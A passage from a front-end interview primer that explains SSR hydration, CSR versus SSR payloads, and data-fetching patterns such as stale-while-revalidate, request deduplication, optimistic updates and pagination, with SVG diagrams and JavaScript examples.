  <button>Subscribe</button>
</form>
```

Contrast with the CSR default, where **nothing works without JS** — a JS error or slow bundle means a blank, dead page. Progressive enhancement trades some convenience for **robustness**: the app degrades gracefully instead of failing completely. It pairs naturally with SSR/SSG (real HTML to enhance) and is essentially impossible with pure CSR (no meaningful HTML to start from).

### Q14. Your SSR app has a great LCP but users complain buttons feel laggy. What's happening and how do you fix it?

This is the **classic hydration problem** (Q2, Q3): SSR gave you fast, real HTML (great LCP), but the page isn't interactive until the client **hydrates** — and if the app is large, hydration is a **long main-thread task** running exactly when users start clicking. The symptom is a great loading metric (**LCP**) and a poor interactivity metric (**INP**): the buttons *look* ready but the handlers aren't attached, so early clicks are dropped or delayed.

Diagnose it: record a Performance trace and look for a big scripting long task shortly after paint (the hydration), and check field **INP** — it'll be poor while LCP is fine.

Fixes, roughly in order of leverage:

- **Ship less JS** — code-split, remove heavy dependencies, defer non-critical scripts. Smaller bundle = shorter hydration.
- **Partial / progressive hydration** — hydrate interactive islands first (especially above-the-fold controls), lazy-hydrate the rest on idle/visibility/interaction.
- **Streaming SSR + selective hydration** — let sections hydrate as they stream rather than all at once.
- **Move logic server-side** (RSC-style) so non-interactive components ship no JS to hydrate.
- **Progressive enhancement** — make critical actions (forms) work via native HTML so they aren't dead during the gap.

The framing that lands in an interview: "great LCP, bad INP = a hydration problem — cut or defer the JS you hydrate."

### Q15. Compare the total work done by CSR vs SSR. Does SSR always send less to the client?

**No — SSR often sends *more* total bytes/work, not less.** The win isn't less work; it's **better ordering** of the work so content appears sooner.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 220" role="img" aria-label="CSR sends a shell and the bundle, SSR sends full HTML, the same bundle and serialized data" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">What each strategy sends</text>
  <text x="14" y="42" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">CSR</text>
  <rect x="14" y="50" width="50" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="39.0" y="70.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">shell</text>
  <rect x="68" y="50" width="130" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="133.0" y="70.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.js</text>
  <text x="14" y="98" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">Content shows after JS runs and data arrives.</text>
  <text x="14" y="130" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">SSR</text>
  <rect x="14" y="138" width="108" height="32" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="68.0" y="158.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">full HTML</text>
  <rect x="126" y="138" width="130" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="191.0" y="158.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.js</text>
  <rect x="260" y="138" width="126" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="323.0" y="158.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">serialized data</text>
  <text x="14" y="186" text-anchor="start" font-size="11.5" fill="var(--accent)">Content shows once the HTML arrives.</text>
  <text x="200" y="210" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Often more bytes, better ordered. Widths are illustrative.</text>
</svg>
```

- **CSR** sends: a tiny HTML shell + the JS bundle. The client does *all* the rendering. Total payload = shell + JS + (later) data.
- **SSR** sends: the **fully rendered HTML** *plus* the **same JS bundle** (needed to hydrate) *plus* often serialized data to avoid a re-fetch. So SSR frequently ships **more** than CSR — HTML you'll immediately re-derive on the client during hydration.

```text
CSR bytes:  [ shell ] + [ app.js ]                          → render on client
SSR bytes:  [ full HTML ] + [ app.js ] + [ serialized data ] → hydrate on client
```

Why do it then? Because **the user sees meaningful content after the HTML arrives (step 1)** instead of waiting for JS to download, parse, execute, and fetch data (CSR steps 3-6). SSR trades *more total bytes and server compute* for *earlier first paint and SEO*. The costs are the higher TTFB (server render per request) and the hydration tax on INP. This is exactly why islands/RSC (Q8, Q9) are attractive — they keep SSR's early-paint win while **actually** reducing the JS shipped and hydrated, getting closer to "faster *and* less work."
## State & Data Fetching

### Summary

**What this topic covers**

The hardest problem in a modern front end isn't rendering — it's keeping the screen in sync with data that lives somewhere else. This topic is framework-agnostic: the ideas here apply whether you reach for SWR, React Query, RTK Query, Apollo, or a hand-rolled `fetch` wrapper. Three concern areas live here: (1) **where state lives and what kind it is** — the crucial split between **client state** (owned by the UI) and **server state** (a cache of data that truly lives on a server); (2) **the mechanics of fetching well** — caching, revalidation (stale-while-revalidate), request **deduplication**, cancellation with `AbortController`, and avoiding **request waterfalls**; and (3) **the UX contract of async** — loading / error / empty states, **optimistic updates** with rollback, and pagination vs infinite scroll vs cursors. The 16 questions here take you from "what's the difference between local and server state" to "diagnose this fetch waterfall and this stale-cache bug."

**Mental model**

Treat data on the screen as a **cache, not a source of truth**. The real user record lives in a database behind an API; whatever you hold in memory is a possibly-stale copy. Once you internalise that, the whole problem reshapes: you stop asking "how do I store this data" and start asking "how fresh is my copy, when do I refetch, and what do I show while I wait." **Client state** (is the menu open, what's typed in this input, which tab is active) is synchronous, you own it, and it never goes stale. **Server state** is asynchronous, shared with other clients, and goes stale the moment you fetch it — it needs caching, revalidation, and conflict handling. Most junior data bugs come from cramming server state into a general-purpose client store (Redux, a `useState`) and then hand-writing all the caching, loading flags, and refetch logic that a server-state library gives you for free. The second mental shift: **fetches have a shape over time** — request → pending → (success | error), and often → revalidate. Design for every branch, not just the happy path.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 314" role="img" aria-label="Stale while revalidate between UI, cache and server: the cached copy shows at once, a background refetch replaces it" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">Show the copy, then check it</text>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="10" y="42" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="62" y="58.6" text-anchor="middle">UI</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="73.6" text-anchor="middle">what is on screen</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="62,82 62,152"/>
  <rect fill="var(--accent)" fill-opacity=".25" stroke="var(--accent)" stroke-width="1.4" x="148" y="42" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="58.6" text-anchor="middle">Cache</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="73.6" text-anchor="middle">a copy</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="200,82 200,268"/>
  <rect fill="currentColor" fill-opacity=".06" stroke="currentColor" stroke-opacity=".45" stroke-width="1.3" x="286" y="42" width="104" height="40" rx="8"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="338" y="58.6" text-anchor="middle">Server</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="338" y="73.6" text-anchor="middle">the truth</text>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="338,82 338,268"/>
  <polyline stroke="currentColor" stroke-opacity=".4" stroke-width="1.3" fill="none" points="62,206 62,268"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="62,106 190,106"/>
  <path fill="currentColor" fill-opacity=".8" d="M198,106L190,110.5L190,101.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="131" y="99" text-anchor="middle">needs user 7</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="200,132 72,132"/>
  <path fill="var(--accent)" d="M64,132L72,127.5L72,136.5Z"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="131" y="125" text-anchor="middle">stale copy, now</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="200,158 319,158"/>
  <path fill="currentColor" fill-opacity=".8" d="M327,158L319,162.5L319,153.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="151" text-anchor="middle">revalidate</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="328" y="158" width="20" height="40" rx="3"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="328,198 210,198"/>
  <path fill="currentColor" fill-opacity=".8" d="M202,198L210,193.5L210,202.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="191" text-anchor="middle">fresh data</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="200,228 72,228"/>
  <path fill="var(--accent)" d="M64,228L72,223.5L72,232.5Z"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="131" y="221" text-anchor="middle">swap in</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="10" y="152" width="104" height="54" rx="8"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="175.6" text-anchor="middle">user can read</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="62" y="190.6" text-anchor="middle">while it loads</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="240" text-anchor="middle">cache updated</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="288" text-anchor="middle">Two components asking for the same key</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="303" text-anchor="middle">share one request in flight.</text>
</svg>
```

**Key terms**

- **Client state** — UI-owned, synchronous, never stale (form inputs, toggles, selected tab).
- **Server state** — a cached copy of remote data; async, shared, goes stale.
- **Stale-while-revalidate (SWR)** — show cached (stale) data instantly, refetch in the background, swap in fresh data when it arrives.
- **Revalidation** — refetching to check the cache is still fresh (on focus, on interval, on mutation).
- **Deduplication** — collapsing multiple identical in-flight requests into one.
- **Optimistic update** — apply the expected result to the UI *before* the server confirms, roll back on failure.
- **Request waterfall** — dependent fetches fired sequentially, each waiting for the last, when they could run in parallel.
- **Cursor pagination** — page via an opaque pointer to the last item, not an offset — stable under inserts/deletes.
- **`AbortController`** — the standard way to cancel an in-flight `fetch`.
- **Cache key** — the identity of a query (usually URL + params); same key ⇒ same cache entry ⇒ dedupe.
- **Empty state** — the distinct "loaded successfully but zero results" case, different from loading and from error.

**Why interviewers ask this**

Data fetching is where junior and senior front-end engineers separate most visibly. A junior wires `fetch` into a `useEffect`, sets a loading boolean, and ships — and then the app has race conditions (stale responses overwriting fresh ones), waterfalls (three spinners stacking), no cancellation, and a mutation that doesn't refresh the list. A senior talks about it as a **caching and synchronisation problem**: which data is server state, what the cache key is, when to revalidate, how to dedupe, how optimistic updates roll back, how to cancel stale requests. Interviewers probe this because it's the difference between an app that *works in the demo* and one that *feels fast and stays correct* under real latency and concurrency. Naming the client-vs-server-state distinction unprompted is a strong senior signal.

**Common confusions**

- "State is state" — no. Client state and server state are different problems with different tools; a global store is the wrong home for server state.
- "`useEffect` + `fetch` is data fetching" — it's the *start* of it; it lacks caching, dedupe, cancellation, and revalidation.
- "Optimistic updates just skip the loading state" — they require a **rollback** path and reconciliation with the server's real response.
- "Infinite scroll is just pagination with no buttons" — same fetch mechanics, but different state management, accessibility, and back-button behaviour.
- "Offset pagination is fine" — it double-shows or skips rows when the underlying list mutates between pages; cursors fix that.
- "Cancelling a fetch stops the server work" — `AbortController` stops *your* client from processing the response; the server may still complete it.

**What follows from this topic**

Data fetching sits on top of everything else in this primer. The network mechanics (HTTP/2 multiplexing, caching headers, `ETag`) are covered in the HTTP and Browser Caching topics and cross-referenced with the Networking primer. `AbortController`, `fetch`, WebSockets, and SSE are detailed in the next topic, Web APIs & Browser Capabilities. Race conditions and "microtask vs macrotask" ordering trace back to the Event Loop topic and the Concurrency primer. And loading/error/empty states are also an accessibility concern — announcing state changes is covered in Accessibility & Semantics.

### Q1. What's the difference between client state and server state, and why does it matter?

**Client state** is owned by the UI: is a dropdown open, what's typed in a search box, which tab is selected, the current theme. It's synchronous, it never "goes stale," and no other user or tab can change it out from under you.

**Server state** is a *cached copy* of data that actually lives on a server: the list of users, the current user's profile, a product's price. It's asynchronous to read, it's **shared** (another client can change it), and it **goes stale** the moment you fetch it.

They matter because they need completely different tooling. Client state wants a simple store (`useState`, a signal, a small Redux slice). Server state wants caching, background revalidation, deduplication, and cancellation — which is exactly what libraries like React Query and SWR provide.

```javascript
// Client state — synchronous, UI-owned
const [isMenuOpen, setMenuOpen] = useState(false);

// Server state — a cache of remote data; needs freshness handling
const { data, isStale } = useQuery('user', () => fetch('/api/user'));
```

The classic anti-pattern is stuffing server state into a general client store and then re-implementing caching, loading flags, and refetch-on-mutation by hand — badly.

### Q2. Explain stale-while-revalidate. Why is it the default caching strategy for UIs?

Stale-while-revalidate (SWR) means: **serve the cached copy immediately, even if it might be stale, and refetch in the background; when fresh data arrives, swap it in.**

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="The page gets the cached copy at once while a background refetch brings fresh data" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Stale-while-revalidate</text>
  <rect x="18" y="30" width="92" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="64.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Page</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="64.0,58.0 64.0,224.0"/>
  <rect x="154" y="30" width="92" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Cache</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="200.0,58.0 200.0,224.0"/>
  <rect x="290" y="30" width="92" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="336.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Server</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="336.0,58.0 336.0,224.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="64.0,86.0 193.0,86.0"/>
  <path d="M200.0,86.0L193.0,90.0L193.0,82.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="132" y="80" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">read</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="200.0,116.0 71.0,116.0"/>
  <path d="M64.0,116.0L71.0,112.0L71.0,120.0Z" fill="var(--accent)"/>
  <text x="132" y="110" text-anchor="middle" font-size="11.5" fill="var(--accent)">stale, now</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,146.0 329.0,146.0"/>
  <path d="M336.0,146.0L329.0,150.0L329.0,142.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="268" y="140" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">refetch</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="336.0,176.0 207.0,176.0"/>
  <path d="M200.0,176.0L207.0,172.0L207.0,180.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="268" y="170" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">fresh data</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="200.0,206.0 71.0,206.0"/>
  <path d="M64.0,206.0L71.0,202.0L71.0,210.0Z" fill="var(--accent)"/>
  <text x="132" y="200" text-anchor="middle" font-size="11.5" fill="var(--accent)">swap in</text>
  <text x="200" y="250" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">No spinner on a warm cache; correctness follows shortly.</text>
</svg>
```

The user sees data instantly (no spinner on a warm cache), and correctness catches up a moment later. It trades a brief window of possibly-stale data for a dramatic perceived-performance win.

```text
t0  user opens page  → cache has data  → render stale data NOW
t0  (in background)  → fire refetch
t1  refetch resolves → data changed?   → re-render with fresh data
```

It's the default for UIs because most data tolerates being a few seconds stale, and users hate spinners far more than they hate a value that updates itself half a second later. You tune it with knobs: revalidate on window focus, on reconnect, on an interval, or after a mutation. For data that must never be stale (a bank balance mid-transfer, a checkout total), you opt *out* — force a fresh fetch and block on it.

### Q3. How would you fetch data with `useEffect` + `fetch`, and what's wrong with the naive version?

The naive version:

```javascript
function UserProfile({ id }) {
  const [user, setUser] = useState(null);
  useEffect(() => {
    fetch(`/api/users/${id}`).then(r => r.json()).then(setUser);
  }, [id]);
  // ...
}
```

Problems, roughly in order of severity:

1. **Race condition** — if `id` changes fast, an older, slower response can resolve *after* a newer one and overwrite it. You render the wrong user.
2. **No cancellation** — the stale request keeps running.
3. **No error or loading state** — a rejected promise is swallowed; the UI hangs on `null`.
4. **No caching or dedupe** — every mount refetches; two components asking for the same `id` fire two requests.

The minimum fix uses `AbortController` and an ignore flag:

```javascript
useEffect(() => {
  const ctrl = new AbortController();
  setStatus('loading');
  fetch(`/api/users/${id}`, { signal: ctrl.signal })
    .then(r => { if (!r.ok) throw new Error(r.status); return r.json(); })
    .then(u => setUser(u) & setStatus('success'))
    .catch(e => { if (e.name !== 'AbortError') setStatus('error'); });
  return () => ctrl.abort();      // cancel on id change / unmount
}, [id]);
```

Even this lacks caching and dedupe — which is the whole argument for a server-state library.

### Q4. What is a request waterfall, and how do you fix it?

A **request waterfall** is a chain of fetches that run sequentially because each depends on (or is merely code-positioned after) the previous one — even when they could run in parallel.

```text
Waterfall (bad):
  fetch user       ├────┤
  fetch user.orgId      ├────┤        (waited for user)
  fetch org.plan             ├────┤   (waited for org)
  total: 3× round-trips

Parallel (good):
  fetch user       ├────┤
  fetch settings   ├────┤             (independent — fire together)
  total: 1× round-trip
```

Fixes, in order of preference:

- **Parallelise independent fetches** with `Promise.all` instead of `await`-ing them one at a time.
- **Prefetch** data you know you'll need before the component that needs it mounts (on hover, on route intent, at the router/loader level).
- **Move fetching up** to a route loader or server component so the server does the dependent hops close to the database instead of across the network to the browser.
- **Colocate + hoist**: don't let a child component trigger a fetch that a parent could have started earlier.

The tell in an interview: three stacked spinners appearing one after another. That's a waterfall you can usually collapse into one.

### Q5. Walk through an optimistic update, including rollback.

An optimistic update applies the *expected* result to the UI immediately, before the server confirms — so a "like" button feels instant. If the server rejects, you roll back.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="Snapshot, apply, send, then reconcile on success or roll back on failure" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">An optimistic update</text>
  <rect x="14" y="34" width="172" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="100.0" y="53.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">1. Snapshot old value</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="186.0,49.0 207.0,49.0"/>
  <path d="M214.0,49.0L207.0,53.0L207.0,45.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="214" y="34" width="172" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="300.0" y="53.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">2. Show new value</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="300.0,64.0 300.0,88.0 200.0,88.0 200.0,97.0"/>
  <path d="M200.0,104.0L196.0,97.0L204.0,97.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="120" y="104" width="160" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="123.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">POST to the server</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="150.0,134.0 150.0,152.0 100.0,152.0 100.0,165.0"/>
  <path d="M100.0,172.0L96.0,165.0L104.0,165.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="250.0,134.0 250.0,152.0 300.0,152.0 300.0,165.0"/>
  <path d="M300.0,172.0L296.0,165.0L304.0,165.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="92" y="156" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">ok</text>
  <text x="308" y="156" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">rejected</text>
  <rect x="14" y="172" width="172" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="100.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">3. Reconcile</text>
  <text x="100" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">store server's response</text>
  <rect x="214" y="172" width="172" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="300.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">4. Roll back</text>
  <text x="300" y="218" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">restore the snapshot</text>
  <text x="200" y="250" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The UI changes at step 2, before the server has answered.</text>
</svg>
```

```javascript
async function toggleLike(postId) {
  const previous = cache.get(postId);              // 1. snapshot for rollback
  cache.set(postId, { ...previous, liked: true }); // 2. apply optimistically
  try {
    const server = await fetch(`/api/posts/${postId}/like`, { method: 'POST' })
      .then(r => { if (!r.ok) throw new Error(); return r.json(); });
    cache.set(postId, server);                     // 3. reconcile with truth
  } catch {
    cache.set(postId, previous);                   // 4. roll back on failure
    showToast('Could not save. Try again.');
  }
}
```

Four steps that matter: **snapshot** the current value, **apply** the optimistic value, **reconcile** with the server's real response on success (the server may have set fields you didn't), and **roll back** to the snapshot on failure. The two mistakes: forgetting rollback (UI lies after an error) and forgetting reconciliation (UI drifts from server truth). Optimistic updates shine for high-frequency, low-stakes actions (likes, toggles, reordering); avoid them for anything where showing an unconfirmed result is dangerous (payment success).

### Q6. What is request deduplication and why do you need it?

Deduplication collapses multiple identical in-flight requests into a single network call. If three components mount at once and all ask for `/api/user`, you want **one** request, not three.

The mechanism: key each request by its identity (URL + params). When a request comes in, check if one with the same key is already in flight; if so, return the *same promise* to all callers.

```javascript
const inFlight = new Map();
function dedupedFetch(url) {
  if (inFlight.has(url)) return inFlight.get(url);   // reuse in-flight promise
  const p = fetch(url).then(r => r.json()).finally(() => inFlight.delete(url));
  inFlight.set(url, p);
  return p;
}
```

Why you need it: component trees fetch redundantly all the time (a list and its header both want the current user), and **SWR-style revalidation** (refetch on focus, on interval) multiplies the opportunity for duplicate calls. Dedupe is what makes "just call `useQuery('user')` everywhere you need the user" cheap — the library guarantees one request. It's the single biggest reason server-state libraries beat hand-rolled `useEffect` fetching.

### Q7. Compare pagination, infinite scroll, and cursor-based pagination.

| | Offset pagination | Infinite scroll | Cursor pagination |
|---|---|---|---|
| Fetch | `?page=2&limit=20` | `?page=2` on scroll | `?after=<cursor>` |
| UX | Numbered pages | Continuous feed | Either |
| Deep links | Yes (`?page=5`) | Hard | Yes (opaque cursor) |
| Stable under inserts | **No** | No (offset) / Yes (cursor) | **Yes** |
| Back button | Clean | Loses scroll position | Depends |

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 256" role="img" aria-label="After an insert, offset pagination repeats row C while a cursor continues at row D" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A row is inserted between two pages</text>
  <text x="14" y="51" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Page 1</text>
  <rect x="100" y="34" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="116.0" y="51.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="136" y="34" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="152.0" y="51.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <rect x="172" y="34" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="188.0" y="51.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <text x="218" y="51" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">last row seen: C</text>
  <text x="14" y="95" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">New list</text>
  <rect x="100" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="116.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">X</text>
  <rect x="136" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="152.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A</text>
  <rect x="172" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="188.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">B</text>
  <rect x="208" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="224.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <rect x="244" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="260.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">D</text>
  <rect x="280" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="296.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">E</text>
  <rect x="316" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="332.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">F</text>
  <rect x="352" y="78" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="368.0" y="95.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">G</text>
  <text x="116" y="120" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">inserted</text>
  <text x="14" y="151" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Offset</text>
  <rect x="100" y="134" width="32" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="116.0" y="151.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">C</text>
  <rect x="136" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="152.0" y="151.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">D</text>
  <rect x="172" y="134" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="188.0" y="151.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">E</text>
  <text x="218" y="151" text-anchor="start" font-size="11.5" fill="var(--accent)">C again: a duplicate</text>
  <text x="14" y="191" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">Cursor</text>
  <rect x="100" y="174" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="116.0" y="191.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">D</text>
  <rect x="136" y="174" width="32" height="26" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
